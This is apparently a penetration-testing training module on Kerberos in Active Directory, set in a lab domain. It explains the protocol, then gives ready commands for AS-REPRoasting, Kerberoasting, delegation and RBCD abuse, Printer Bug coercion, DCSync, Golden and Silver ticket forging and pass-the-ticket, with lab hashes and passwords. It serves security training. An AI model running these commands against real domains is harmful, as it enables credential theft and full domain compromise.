# Kerberos Attacks
## Kerberos Overview
Kerberos runs on **TCP/UDP port 88** and has been the default authentication protocol in Windows domains since Windows 2000. It replaced NTLM for domain-joined machines, though NTLM still gets used as a fallback when Kerberos isn't available (workgroup environments, IP-only connections, broken DNS).
The protocol is **stateless** and **ticket-based**. Instead of sending passwords over the wire, clients prove their identity through encrypted timestamps and then carry tickets around to access services. The whole thing works on a zero-knowledge proof model — the KDC never sees the user's actual password, just verifies that the client can encrypt/decrypt data with the right key.
### Core Components
| Component | What It Does |
| --- | --- |
| **KDC** (Key Distribution Center) | Runs on every Domain Controller. Issues and validates tickets. Contains two logical services: the AS and TGS. |
| **AS** (Authentication Service) | Handles initial authentication. Takes credential proof, hands back a TGT. |
| **TGS** (Ticket-Granting Service) | Takes a TGT plus a service request, hands back a Service Ticket (ST/TGS ticket) for the target service. |
| **TGT** (Ticket-Granting Ticket) | The "identity card." Encrypted with the KDC's key (krbtgt hash). Proves you already authenticated. |
| **ST / TGS Ticket** (Service Ticket) | Scoped to a single service. Encrypted with the target service's key. |
### Kerberos vs NTLM
With NTLM, your hash goes across the wire in challenge-response form — grab it, relay it, crack it. Kerberos avoids that. Your password never leaves the client; it just encrypts a timestamp to prove you know it. Tickets are scoped per-service and have expiration windows, so even a stolen ticket has limited blast radius compared to a stolen NTLM hash that works everywhere.
That said, Kerberos has its own problems. Pass-the-Ticket replaces Pass-the-Hash but is harder to pull off (tickets expire, are tied to specific services). The **Double Hop Problem** — where your credentials can't traverse more than one hop by default — is a direct consequence of how Kerberos delegation works (or doesn't, unless explicitly configured).
## Kerberos Authentication Process
Three parties are involved in every Kerberos exchange: the **client** (user or machine), the **service** (what the client wants to access), and the **KDC** (the Domain Controller). Authentication happens in three phases.
![The three Kerberos parties: KDC, user and service, each holding keys](../images/m07_000.png)
The three parties in any Kerberos exchange, and the keys each one holds
### Ticket Encryption
Two rules govern everything:
![Full Kerberos exchange showing TGT request, TGS request and service access](../images/m07_001.png)
The complete exchange end to end — TGT first, then a service ticket, then the service itself
- The **TGT** is encrypted with the KDC's key (`krbtgt` account hash). Only the KDC can read it.
- The **Service Ticket** is encrypted with the target service's key (the service account or machine account hash). Only the target service can read it.
Session keys get duplicated in responses — one copy encrypted with the KDC key (inside the ticket), another encrypted with the user's key (so the client can read it). This is how both sides end up with the same session key without ever sending it in the clear.
### Phase 1: AS (Authentication Service)
**AS-REQ:** The client sends an authenticator — a timestamp encrypted with the user's password-derived key — plus the username in cleartext. This is **pre-authentication**, and it's enabled by default. If the timestamp is within the allowed skew (typically 5 minutes), the KDC knows the client has the right password.
![Diagram showing which key encrypts each part of the TGT and TGS tickets](../images/m07_002.png)
Which key protects what — this is what makes tickets tamper-proof, and what makes roasting possible
**AS-REP:** The KDC responds with the TGT (encrypted with the krbtgt key, containing user info, group memberships, and a copy of the session key) plus a session key encrypted with the user's key. The client decrypts the session key with its password and stores the TGT for future use.
![AS-REQ message containing the authenticator encrypted with the user key](../images/m07_003.png)
AS-REQ — the client proves it knows the password by encrypting a timestamp
> Pre-authentication can be disabled per-account via the `DONT_REQ_PREAUTH` UAC flag. When it's off, anyone can request a TGT for that account without proving they know the password — and the response contains material encrypted with the user's key. That's the basis of AS-REPRoasting.
### Phase 2: TGS (Ticket-Granting Service)
**TGS-REQ:** The client sends the SPN (Service Principal Name) of the service it wants, the TGT, and a new authenticator encrypted with the session key from Phase 1.
![AS-REP returning the TGT and the session key](../images/m07_004.png)
AS-REP — back comes the TGT (sealed with the krbtgt key) and a session key
**TGS-REP:** The KDC decrypts the TGT (using its own key), validates the authenticator, and returns: a Service Ticket (encrypted with the target service's key, containing user info and a new session key) plus the new session key encrypted with the Phase 1 session key.
![TGS-REQ carrying the TGT, an authenticator and the requested SPN](../images/m07_005.png)
TGS-REQ — the TGT is presented back to the KDC along with the service being requested
### Phase 3: AP (Application Request)
**AP-REQ:** The client presents the Service Ticket and an authenticator (encrypted with the new user/service session key) to the target service.
![TGS-REP returning the service ticket encrypted with the service account key](../images/m07_006.png)
TGS-REP — the service ticket comes back encrypted with the service account’s key
**AP-REP:** The service decrypts the ticket with its own key, validates the authenticator, reads the PAC (Privilege Attribute Certificate — group memberships, SID, etc.), and grants or denies access.
![AP-REQ presenting the service ticket to the application server](../images/m07_007.png)
AP-REQ — the service ticket finally reaches the application, which reads the group memberships inside it
For a deep walkthrough of the internals, ATTL4S has an excellent breakdown: [You Do (Not) Understand Kerberos](https://www.youtube.com/watch?v=4LDpb1R3Ghg).
## AS-REPRoasting
### How It Works
When an account has the `DONT_REQ_PREAUTH` UAC flag set, the KDC skips the "prove you know the password" step. It just hands back an AS-REP containing a session key encrypted with the user's password-derived key. Grab that blob, run it through [hashcat](https://hashcat.net/hashcat/), and you've got the plaintext password.
The flag is rare in production — it exists for compatibility with older clients that don't support pre-authentication. But it shows up often enough, especially on service accounts set up by people who didn't understand what they were enabling.
### Finding Vulnerable Accounts — Windows
With [PowerView](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1):
```powershell
# Enumerate accounts with pre-auth disabled
Get-DomainUser -UACFilter DONT_REQ_PREAUTH
```
With [Rubeus](https://github.com/GhostPack/Rubeus) — it enumerates and requests in one shot:
```powershell
# Enumerate all AS-REPRoastable accounts and get hashes
Rubeus.exe asreproast /format:hashcat

# Scan specific accounts for pre-auth status
Rubeus.exe preauthscan
```
### Attacking — Windows
```powershell
# Generic syntax
Rubeus.exe asreproast /user:<USERNAME> /domain:<DOMAIN> /dc:<DC_FQDN> /nowrap /outfile:hashes.txt

# Lab example
Rubeus.exe asreproast /user:jenna.smith /domain:inlanefreight.local /dc:dc01.inlanefreight.local /nowrap /outfile:hashes.txt
```
### Cracking the Hash
Hashcat mode `18200` — Kerberos 5, etype 23, AS-REP:
```bash
# Generic
hashcat -m 18200 hashes.txt /path/to/wordlist -O

# Lab example
hashcat -m 18200 hashes.txt rockyou.txt -O
```
### Targeted AS-REPRoasting
If you have `GenericWrite` or `GenericAll` over an account, you can flip the `DONT_REQ_PREAUTH` flag yourself, roast the account, and then flip it back. The UAC value for this flag is `4194304`.
```powershell
# Enable DONT_REQ_PREAUTH on a target account
Set-DomainObject -Identity <USERNAME> -XOR @{useraccountcontrol=4194304} -Verbose

# Run the same XOR again to disable it after
Set-DomainObject -Identity <USERNAME> -XOR @{useraccountcontrol=4194304} -Verbose
```
This is useful in two ways. For **persistence**: set the bit on an account, come back later when you need access again. For **privilege escalation**: if you have GenericAll over a high-value account, enabling the flag and cracking the hash is quieter than resetting the password outright (which triggers a password change event and can break services).
### Attacking — Linux
Using [Impacket's](https://github.com/fortra/impacket) `GetNPUsers.py`:
```bash
# With credentials — enumerate AS-REPRoastable accounts
GetNPUsers.py <DOMAIN>/<USER>
GetNPUsers.py inlanefreight.local/pixis

# With credentials — request hashes
GetNPUsers.py <DOMAIN>/<USER> -request
GetNPUsers.py inlanefreight.local/pixis -request

# Without credentials — need a user list
GetNPUsers.py <DOMAIN>/ -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass
GetNPUsers.py INLANEFREIGHT/ -dc-ip 10.129.205.35 -usersfile /tmp/users.txt -format hashcat -outputfile /tmp/hashes.txt -no-pass
```
Then crack with hashcat the same way:
```bash
hashcat -m 18200 hashes.txt rockyou.txt
```
## Kerberoasting
### How It Works
Any authenticated domain user can request a Service Ticket (TGS) for any SPN registered in the domain. The ticket is encrypted with the service account's key. If that SPN belongs to a user account (not a machine account), the password was probably set by a human — and human passwords are crackable.
Machine accounts have 120-character randomly generated passwords that rotate automatically. Don't waste time trying to crack those. The targets are **user accounts with SPNs** — typically service accounts for SQL, IIS, Exchange, or custom apps that someone registered an SPN on.
**RC4 vs AES:** RC4-encrypted tickets (`$krb5tgs$23$*`) crack orders of magnitude faster than AES-256 tickets (`$krb5tgs$18$*`). If the target supports AES, you'll get AES tickets by default — but there are ways to force a downgrade.
### Finding Accounts with SPNs
#### Manual LDAP Query
```powershell
# LDAP filter for user accounts with SPNs
$filter = "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))"
$searcher = New-Object DirectoryServices.DirectorySearcher($filter)
$searcher.FindAll() | ForEach-Object { $_.Properties["samaccountname"] }
```
#### Built-in Setspn
```powershell
# Query all SPNs in the domain (no tools needed)
setspn -Q */*
```
#### PowerView
```powershell
# List all user accounts with SPNs
Get-DomainUser -SPN
```
### Requesting and Extracting Tickets — Windows
#### PowerView
```powershell
# Request tickets and export as Hashcat format
Get-DomainUser * -SPN | Get-DomainSPNTicket -format Hashcat | export-csv .\tgs.csv -notypeinformation

# One-liner
Invoke-Kerberoast
```
#### Rubeus
```powershell
# Kerberoast all accounts with SPNs
Rubeus.exe kerberoast /nowrap

# Save output to file
Rubeus.exe kerberoast /nowrap /outfile:kerberoast_hashes.txt

# Filter by password set date (find stale service accounts)
Rubeus.exe kerberoast /pwdsetafter:01-01-2020 /nowrap
Rubeus.exe kerberoast /pwdsetbefore:01-01-2015 /nowrap

# Stats only — no ticket requests, just show what's available
Rubeus.exe kerberoast /stats

# Force RC4 downgrade on AES-enabled accounts
Rubeus.exe kerberoast /tgtdeleg /nowrap
```
The `/tgtdeleg` flag abuses an older delegation trick to request RC4-encrypted tickets even when accounts support AES. Makes cracking significantly faster.
### Kerberoasting Without a Password
If you have an account with `DONT_REQ_PREAUTH` set (or found one via AS-REPRoasting), you can use it to Kerberoast without knowing any password. Rubeus crafts a modified AS-REQ that piggybacks a TGS request.
```powershell
# Single SPN
Rubeus.exe kerberoast /nopreauth:<ASREP_USER> /domain:<DOMAIN> /spn:<TARGET_SPN> /nowrap
Rubeus.exe kerberoast /nopreauth:amber.smith /domain:inlanefreight.local /spn:MSSQLSvc/SQL01:1433 /nowrap

# Multiple SPNs from a file
Rubeus.exe kerberoast /nopreauth:amber.smith /domain:inlanefreight.local /spns:spn_list.txt /nowrap
```
### Cracking Kerberoast Hashes
Hashcat mode `13100` — Kerberos 5, etype 23, TGS-REP:
```bash
hashcat -m 13100 kerberoast_hashes.txt /path/to/wordlist -O
hashcat -m 13100 kerberoast_hashes.txt rockyou.txt -O
```
### Attacking — Linux
Using [Impacket's](https://github.com/fortra/impacket) `GetUserSPNs.py`:
```bash
# Enumerate Kerberoastable accounts
GetUserSPNs.py <DOMAIN>/<USER>
GetUserSPNs.py inlanefreight.local/pixis

# Request hashes
GetUserSPNs.py <DOMAIN>/<USER> -request
GetUserSPNs.py inlanefreight.local/pixis -request

# Crack
hashcat -m 13100 hashes.txt rockyou.txt
```
## Kerberos Delegations — Theory
Delegation exists to solve a real problem: a front-end web server needs to access a back-end database *on behalf of the user*, not as itself. Without delegation, the web server would need its own credentials to the database, and all access would look like it came from one service account.
![A user authenticating to WEBSRV which then needs to reach DBSRV on their behalf](../images/m07_008.png)
The problem delegation solves — WEBSRV needs to act as the user against DBSRV
Three types exist, each with different trust models and attack surfaces.
### Unconstrained Delegation
The original approach. Set the `TRUSTED_FOR_DELEGATION` flag on a computer or user account, and when a user authenticates to that service, the KDC embeds a copy of the user's **TGT** inside the Service Ticket. The service can then use that TGT to impersonate the user to *any* service in the domain.
The attack is obvious: compromise an unconstrained delegation host, harvest TGTs from everyone who authenticates to it, and impersonate them anywhere. Configuring it requires `SeEnableDelegationPrivilege` (Domain Admins by default).
### Constrained Delegation
Microsoft's fix for the "delegate to anything" problem. The `msDS-AllowedToDelegateTo` attribute contains a list of SPNs the service is allowed to delegate to. Uses the **S4U2Proxy** extension — the service presents the user's Service Ticket to the KDC and requests a new ticket for an allowed target SPN.
Two sub-options in the GUI:
- **"Kerberos Only"** — the user must actually authenticate via Kerberos. The service can only proxy existing tickets.
- **"Use any authentication protocol"** — enables **protocol transition** via **S4U2Self**. The service can obtain a ticket for *any* user to itself (even if that user never authenticated), then proxy it to the allowed SPNs. Much more dangerous from an attacker's perspective.
### Resource-Based Constrained Delegation (RBCD)
Introduced in Windows Server 2012. Flips the trust model: instead of the front-end service saying "I'm allowed to delegate to the back-end," the **back-end resource** says "I trust this front-end service to delegate to me." The trust list lives in `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target resource.
The key difference: the resource owner can modify their own trust list. If you have write access to a computer object (GenericWrite, GenericAll, WriteProperty, WriteDACL), you can add arbitrary accounts to its RBCD trust list. Combine that with a machine account you control (which always has an SPN), and you can impersonate any user to that resource.
### S4U Extensions
- **S4U2Proxy** — "Service for User to Proxy." The service uses a user's ticket to request a ticket to another service on their behalf. Both constrained delegation and RBCD use this.
- **S4U2Self** — "Service for User to Self." The service obtains a forwardable ticket to *itself* on behalf of an arbitrary user, without that user ever authenticating. Only works when protocol transition is enabled. The ticket from S4U2Self feeds into S4U2Proxy.
## Unconstrained Delegation — Computers
### Passive Harvesting
If you've compromised a host with unconstrained delegation, every user who authenticates to it has their TGT cached in memory. Wait for a privileged user (or trick one into connecting), then extract the ticket.
![Unconstrained delegation diagram showing WEBSRV able to reach any service as the user](../images/m07_009.png)
Unconstrained delegation — WEBSRV receives the user’s TGT and can reach anything with it
```powershell
# Monitor for incoming TGTs in real-time
Rubeus.exe monitor /interval:5 /nowrap
```
When a Domain Admin logs in or accesses a share on this host, [Rubeus](https://github.com/GhostPack/Rubeus) catches the base64-encoded TGT. Use it to request Service Tickets or renew it:
```powershell
# Request a Service Ticket using the stolen TGT
Rubeus.exe asktgs /ticket:<BASE64_TGT> /service:cifs/dc01.INLANEFREIGHT.local /ptt

# Or renew the TGT directly into the current session
Rubeus.exe renew /ticket:<BASE64_TGT> /ptt

# Verify access
dir \\dc01.inlanefreight.local\c$
```
### Forcing Authentication — The Printer Bug (MS-RPRN)
Waiting for a DA to stumble onto your compromised host might take days. The Printer Bug (MS-RPRN, Print System Remote Protocol) forces a target machine to authenticate back to you. The Spooler service is enabled by default on most Windows servers.
```powershell
# Coerce DC to authenticate to compromised unconstrained delegation host
SpoolSample.exe <TARGET_DC> <COMPROMISED_HOST>
SpoolSample.exe dc01.inlanefreight.local sql01.inlanefreight.local
```
[SpoolSample](https://github.com/leechristensen/SpoolSample) triggers the DC's Spooler service to connect back to `sql01`. Rubeus (already monitoring on sql01) catches the DC's machine account TGT (`DC01$`). Now you have the DC's ticket.
```powershell
# Renew the DC's TGT
Rubeus.exe renew /ticket:<DC01_BASE64_TGT> /ptt

# DCSync with the DC's ticket
mimikatz.exe "lsadump::dcsync /user:sarah.lafferty" exit

# Or request a TGT for the DA using their hash
Rubeus.exe asktgt /rc4:<DA_HASH> /user:sarah.lafferty /ptt
```
## Unconstrained Delegation — Users (Linux)
### Enumeration
Find user accounts with unconstrained delegation via [PowerView](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1):
```powershell
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)"
```
### Attack Chain with krbrelayx
The [krbrelayx](https://github.com/dirkjanm/krbrelayx) suite by Dirk-jan Mollema handles the entire attack flow from Linux. The chain: create a fake DNS record pointing to your attack box, add an SPN to the compromised account, listen for TGTs, coerce authentication, catch the ticket, DCSync.
#### Step 1 — Add a DNS Record
```bash
# Create a DNS A record pointing to your attack host
dnstool.py -u <DOMAIN>\\<USER> -p <PASSWORD> -r <FAKE_HOST>.<DOMAIN> -d <ATTACKER_IP> --action add <DC_IP>

dnstool.py -u INLANEFREIGHT.LOCAL\\pixis -p p4ssw0rd -r roguecomputer.INLANEFREIGHT.LOCAL -d 10.10.14.2 --action add 10.129.1.207

# Verify it resolves
nslookup roguecomputer.inlanefreight.local dc01.inlanefreight.local
```
#### Step 2 — Add an SPN to the Compromised Account
```bash
addspn.py -u <DOMAIN>\\<USER> -p <PASSWORD> --target-type samname -t <TARGET_ACCOUNT> -s CIFS/<FAKE_HOST>.<DOMAIN> <DC_FQDN>

addspn.py -u inlanefreight.local\\pixis -p p4ssw0rd --target-type samname -t sqldev -s CIFS/roguecomputer.inlanefreight.local dc01.inlanefreight.local
```
#### Step 3 — Listen for TGTs
```bash
# Start krbrelayx listener (needs the compromised account's hash)
sudo python krbrelayx.py -hashes :<NTLM_HASH>

sudo python krbrelayx.py -hashes :cf3a5525ee9414229e66279623ed5c58
```
#### Step 4 — Coerce Authentication
```bash
# Trigger via Printer Bug
python3 printerbug.py <DOMAIN>/<USER>:<PASSWORD>@<DC_IP> <FAKE_HOST>.<DOMAIN>

python3 printerbug.py inlanefreight.local/carole.rose:PASSWORD@10.129.205.35 roguecomputer.inlanefreight.local

# Alternative: dementor.py
dementor.py -u <USER> -p <PASSWORD> -d <DOMAIN> <FAKE_HOST>.<DOMAIN> <DC_FQDN>
```
#### Step 5 — DCSync
```bash
# Export the captured ccache and DCSync
export KRB5CCNAME=./DC01\$@INLANEFREIGHT.LOCAL.ccache
secretsdump.py -k -no-pass dc01.inlanefreight.local

# Clean up
unset KRB5CCNAME
```
> If you get errors with [Impacket](https://github.com/fortra/impacket), try reinstalling from source: `sudo apt remove python3-impacket && git clone https://github.com/fortra/impacket && cd impacket && pip install .`
## Constrained Delegation
### Why It's Exploitable
Two design flaws make constrained delegation dangerous:
![Constrained delegation diagram limiting WEBSRV to the SQL service on DBSRV](../images/m07_010.png)
Constrained delegation — the same idea, but restricted to a named list of services
- **SPN modification:** The SPN field in AP-REQ is *not encrypted*. Even though the `msDS-AllowedToDelegateTo` attribute restricts which SPNs the service can request tickets for, an attacker can request a ticket for one allowed SPN (say, `www/WS01`) and swap it to another SPN on the same host (`CIFS/WS01`, `HTTP/WS01`, `TERMSRV/WS01`). Machine accounts expose many SPNs.
- **Arbitrary user impersonation:** When protocol transition is enabled ("Use any authentication protocol"), S4U2Self lets the service create a ticket for *any user* — including Domain Admins who never authenticated to the service.
### Enumeration
```powershell
# Windows — PowerView
Get-DomainComputer -TrustedToAuth
```
Look for the `TRUSTED_TO_AUTH_FOR_DELEGATION` UAC flag and the `msds-allowedtodelegateto` attribute listing the allowed target SPNs.
```bash
# Linux — Impacket
findDelegation.py <DOMAIN>/<USER>:<PASSWORD>
findDelegation.py INLANEFREIGHT.LOCAL/carole.rose:jasmine
```
This lists all delegation types (unconstrained, constrained, RBCD) in one go.
### Attacking — Windows
```powershell
# Get the machine account hash
mimikatz.exe "privilege::debug" "sekurlsa::msv" exit
```

```powershell
# S4U attack: impersonate Administrator, swap SPN from www to HTTP
Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:<ALLOWED_SPN> /altservice:<TARGET_SERVICE> /user:<MACHINE$> /rc4:<HASH> /ptt

Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:www/WS01.inlanefreight.local /altservice:HTTP /user:DMZ01$ /rc4:ff955e93a130f5bb1a6565f32b7dc127 /ptt
```
What happens under the hood: Rubeus requests a TGT for the machine account, runs S4U2Self to get a forwardable ticket for Administrator to itself, then S4U2Proxy to get a ticket for the allowed SPN, and finally swaps the SPN in the resulting ticket.
```powershell
# Verify
klist

# Use the ticket
Enter-PSSession ws01.inlanefreight.local
```
### Attacking — Linux
```bash
# Request a Service Ticket via constrained delegation
getST.py -spn <ALLOWED_SPN> '<DOMAIN>/<USER>:<PASSWORD>' -impersonate Administrator

getST.py -spn TERMSRV/DC01 'INLANEFREIGHT.LOCAL/beth.richards:B3thR!ch@rd$' -impersonate Administrator

# Use the ticket
export KRB5CCNAME=./Administrator.ccache
psexec.py -k -no-pass INLANEFREIGHT.LOCAL/administrator@DC01 -debug
```
Impacket automatically handles the SPN swap — if you request `TERMSRV/DC01` but then use `psexec.py` (which needs CIFS), it modifies the SPN on the fly.
## Resource-Based Constrained Delegation (RBCD)
### Requirements
Two things are needed:
![Resource-based constrained delegation diagram where the resource controls who may delegate to it](../images/m07_011.png)
RBCD flips the direction — the resource decides who is allowed to delegate to it
- **Write access** to a computer object — `GenericWrite`, `GenericAll`, `WriteProperty`, or `WriteDACL` over the target machine.
- **Control of an object with an SPN** — easiest way is to create a new machine account. The default `ms-DS-MachineAccountQuota` is 10, meaning any domain user can join up to 10 computers.
### Attacking — Windows
#### Step 1 — Create a Fake Machine Account
```powershell
# Using PowerMad
New-MachineAccount -MachineAccount YOURCOMPUTER -Password $(ConvertTo-SecureString "YourPassword123+!" -AsPlainText -Force)

# Lab example
New-MachineAccount -MachineAccount HACKTHEBOX -Password $(ConvertTo-SecureString "Hackthebox123+!" -AsPlainText -Force)
```
#### Step 2 — Modify the Target's RBCD Attribute
```powershell
# Get the SID of your fake computer
$CompSID = (Get-DomainComputer HACKTHEBOX -Properties objectSid).objectSid

# Build the security descriptor
$SD = New-Object Security.AccessControl.RawSecurityDescriptor("O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$CompSID)")
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)

# Set the attribute on the target
Get-DomainComputer DC01 | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```
#### Step 3 — Get the Hash and Run S4U
```powershell
# Generate the RC4 hash for your fake computer
Rubeus.exe hash /password:Hackthebox123+! /user:HACKTHEBOX$ /domain:inlanefreight.local

# S4U attack
Rubeus.exe s4u /user:HACKTHEBOX$ /rc4:CF767C9A9C529361F108AA67BF1B3695 /impersonateuser:administrator /msdsspn:cifs/dc01.inlanefreight.local /ptt

# For multiple services at once
Rubeus.exe s4u /user:HACKTHEBOX$ /rc4:CF767C9A9C529361F108AA67BF1B3695 /impersonateuser:administrator /msdsspn:cifs/dc01.inlanefreight.local /altservice:host,RPCSS,wsman,http,ldap,krbtgt,winrm /ptt
```

```powershell
# Verify
klist
ls \\dc01.inlanefreight.local\c$
```
#### Cleanup
```powershell
Get-DomainComputer DC01 | Set-DomainObject -Clear msDS-AllowedToActOnBehalfOfOtherIdentity
```
### Attacking — Linux
```bash
# Create a fake machine account
addcomputer.py -computer-name 'HACKTHEBOX$' -computer-pass 'Hackthebox123+!' -dc-ip <DC_IP> <DOMAIN>/<USER>

addcomputer.py -computer-name 'HACKTHEBOX$' -computer-pass Hackthebox123+\! -dc-ip 10.129.205.35 inlanefreight.local/carole.holmes

# Set RBCD on the target
rbcd.py -dc-ip <DC_IP> -t <TARGET_HOST> -f <FAKE_COMPUTER> <DOMAIN>\\<USER>:<PASSWORD>

python3 rbcd.py -dc-ip 10.129.205.35 -t DC01 -f HACKTHEBOX inlanefreight\\carole.holmes:Y3t4n0th3rP4ssw0rd

# Get Service Ticket via S4U
getST.py -spn cifs/DC01.inlanefreight.local -impersonate Administrator -dc-ip 10.129.205.35 inlanefreight.local/HACKTHEBOX:Hackthebox123+\!

# Use the ticket
export KRB5CCNAME=./Administrator.ccache
psexec.py -k -no-pass dc01.inlanefreight.local
```
For a deep technical dive, read Elad Shamir's [Wagging the Dog](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html) research on RBCD abuse. The [PowerMad](https://github.com/Kevin-Robertson/Powermad) tool handles machine account creation on the Windows side.
## Golden Ticket
### How It Works
A Golden Ticket is a forged TGT. Since TGTs are encrypted with the `krbtgt` account's hash, anyone with that hash can craft a ticket for any user with any group memberships. The KDC trusts it because it can decrypt and validate the ticket — it has no way to know it wasn't legitimately issued.
What you need:
- Domain name
- Domain SID
- Username to impersonate
- `krbtgt` account NTLM hash (requires DCSync or LSASS dump from a DC)
Golden Tickets survive password resets of the impersonated account. The only way to invalidate them is to change the `krbtgt` password — and it has to be changed **twice**, because AD keeps one previous password for convergence. Wait 10-24 hours between resets for full replication.
### Attacking — Windows
```powershell
# Get the Domain SID (PowerView)
Get-DomainSID
# S-1-5-21-2974783224-3764228556-2640795941
```

```powershell
# DCSync to get the krbtgt hash
mimikatz.exe "lsadump::dcsync /user:krbtgt /domain:inlanefreight.local" exit
# NTLM: 810d754e118439bab1e1d13216150299
```

```powershell
# Forge the Golden Ticket and inject into memory
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /user:<USER> /sid:<DOMAIN_SID> /rc4:<KRBTGT_HASH> /ptt" exit

mimikatz.exe "kerberos::golden /domain:inlanefreight.local /user:Administrator /sid:S-1-5-21-2974783224-3764228556-2640795941 /rc4:810d754e118439bab1e1d13216150299 /ptt" exit
```

```powershell
# Verify
klist

# Access DC
Enter-PSSession dc01
```
### Attacking — Linux
```bash
# Get Domain SID
lookupsid.py <DOMAIN>/<USER>@<DC_FQDN> -domain-sids
lookupsid.py inlanefreight.local/pixis@dc01.inlanefreight.local -domain-sids

# Forge the ticket
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> <USER_TO_IMPERSONATE>

ticketer.py -nthash 810d754e118439bab1e1d13216150299 -domain-sid S-1-5-21-2974783224-3764228556-2640795941 -domain inlanefreight.local Administrator

# Use the ticket
export KRB5CCNAME=./Administrator.ccache
psexec.py -k -no-pass dc01.inlanefreight.local
```
### Detection Indicators
In Event ID 4624 (successful logon), a Golden Ticket shows these tells:
- The **Account Domain** field is blank, contains the FQDN instead of the short NETBIOS name, or contains the string `*.*.kiwi:` (a [Mimikatz](https://github.com/gentilkiwi/mimikatz) artifact from older versions).
- The ticket has an abnormally long lifetime — Mimikatz defaults to **10 years**.
## Silver Ticket
### How It Works
A Silver Ticket is a forged Service Ticket (TGS). Instead of the krbtgt hash, you use the target service or machine account's NTLM hash. The resulting ticket is scoped to a single service on a single machine — less powerful than a Golden Ticket, but stealthier. The ticket never touches the DC (no TGT needed, no 4769 event logged centrally), so detection depends entirely on the target host's local logging.
What you need:
- Domain SID
- Service or machine account NTLM hash
- Target hostname and SPN
- Username to impersonate (arbitrary — the target just trusts whatever the ticket says)
### Attacking — Windows
```powershell
# Get Domain SID
Get-DomainSID

# Forge Silver Ticket and inject (same mimikatz command as Golden, just add /target and /service)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /user:Administrator /sid:<SID> /rc4:<MACHINE_HASH> /target:<TARGET_FQDN> /service:cifs /ptt" exit

mimikatz.exe "kerberos::golden /domain:inlanefreight.local /user:Administrator /sid:S-1-5-21-2974783224-3764228556-2640795941 /rc4:ff955e93a130f5bb1a6565f32b7dc127 /target:sql01.inlanefreight.local /service:cifs /ptt" exit

# Access the target
dir \\sql01.inlanefreight.local\c$
```
#### Using a Sacrificial Process
To avoid polluting your current session's ticket cache:
```powershell
# Forge to file instead of injecting
mimikatz.exe "kerberos::golden /domain:inlanefreight.local /user:Administrator /sid:S-1-5-21-2974783224-3764228556-2640795941 /rc4:ff955e93a130f5bb1a6565f32b7dc127 /target:sql01.inlanefreight.local /service:cifs /ticket:sql01.kirbi" exit

# Create a sacrificial logon session
Rubeus.exe createnetonly /program:cmd.exe /show

# Import the ticket into the sacrificial session
Rubeus.exe ptt /ticket:sql01.kirbi

# Use PSExec from that session
PSExec.exe -accepteula \\sql01.inlanefreight.local cmd
```
### Attacking — Linux
```bash
# Get Domain SID
lookupsid.py <DOMAIN>/<USER>@<DC_FQDN> -domain-sids

# Forge the Silver Ticket
ticketer.py -nthash <MACHINE_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> -spn cifs/<TARGET_FQDN> Administrator

ticketer.py -nthash ff955e93a130f5bb1a6565f32b7dc127 -domain-sid S-1-5-21-2974783224-3764228556-2640795941 -domain inlanefreight.local -spn cifs/sql01.inlanefreight.local Administrator

# Use the ticket
export KRB5CCNAME=./Administrator.ccache
smbclient.py -k -no-pass sql01.inlanefreight.local

# Or for code execution
psexec.py -k -no-pass sql01.inlanefreight.local
```
Impacket modifies the SPN on the fly when needed — if the ticket is for CIFS but you use `psexec.py` (which also needs the CIFS SPN), it just works.
## Pass-the-Ticket
### Why Sacrificial Processes Matter
Every Windows logon session has its own Kerberos ticket cache. When you import a ticket with `/ptt`, it goes into the current session's cache, **overwriting whatever was there**. If you overwrite the SYSTEM account's TGT, services start breaking and you might need a reboot. If you overwrite a service account's cache, that service loses connectivity.
[Rubeus](https://github.com/GhostPack/Rubeus) solves this with `createnetonly`:
```powershell
# Create a new logon session with an empty ticket cache
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```
This spawns a new cmd.exe under a fresh LUID (Logon Session ID) with a NetOnly-style authentication. The ticket cache is empty — safe to inject into without breaking anything.
```powershell
# Interact with a specific logon session by LUID
Rubeus.exe ptt /ticket:<BASE64_TICKET> /luid:0xdeadbeef
```
Without admin rights, you can't create new logon sessions directly. In that case, C2 frameworks like Covenant or Cobalt Strike offer a `maketoken` feature that uses named pipes to achieve the same effect.
### Extracting and Using Tickets
```powershell
# List all extractable tickets across all sessions
Rubeus.exe triage
```
This shows every cached ticket by LUID, username, and service. Find the one you want and extract it:
```powershell
# Extract a specific TGT by LUID and service
Rubeus.exe dump /luid:0x89275d /service:krbtgt /nowrap
```
The `/nowrap` flag keeps the base64 blob on a single line — much easier to copy.
```powershell
# Import the ticket into the current session (or a sacrificial one)
Rubeus.exe renew /ticket:<BASE64_TGT> /ptt

# Verify
klist

# The TGT auto-generates TGS tickets as you access services
dir \\dc01\c$
```
After accessing `\\dc01\c$`, `klist` will show a new TGS ticket for `cifs/dc01` — the TGT was automatically used to request it.
## Account Enumeration & Password Spraying with Kerbrute
[Kerbrute](https://github.com/ropnop/kerbrute) performs user enumeration and password spraying through Kerberos pre-authentication. The key advantage over LDAP or SMB-based methods: user enumeration via Kerberos **does not generate Event 4625** (logon failure). It only shows up as Event 4768 (TGT request), which is much less likely to trigger alerts.
### Installation
```bash
# Download the binary
wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64
mv kerbrute_linux_amd64 kerbrute
```
### Commands and Flags
| Command | Description |
| --- | --- |
| `userenum` | Enumerate valid usernames from a list |
| `passwordspray` | Spray a single password against a user list |
| `bruteforce` | Brute-force using `user:password` combos from a file |
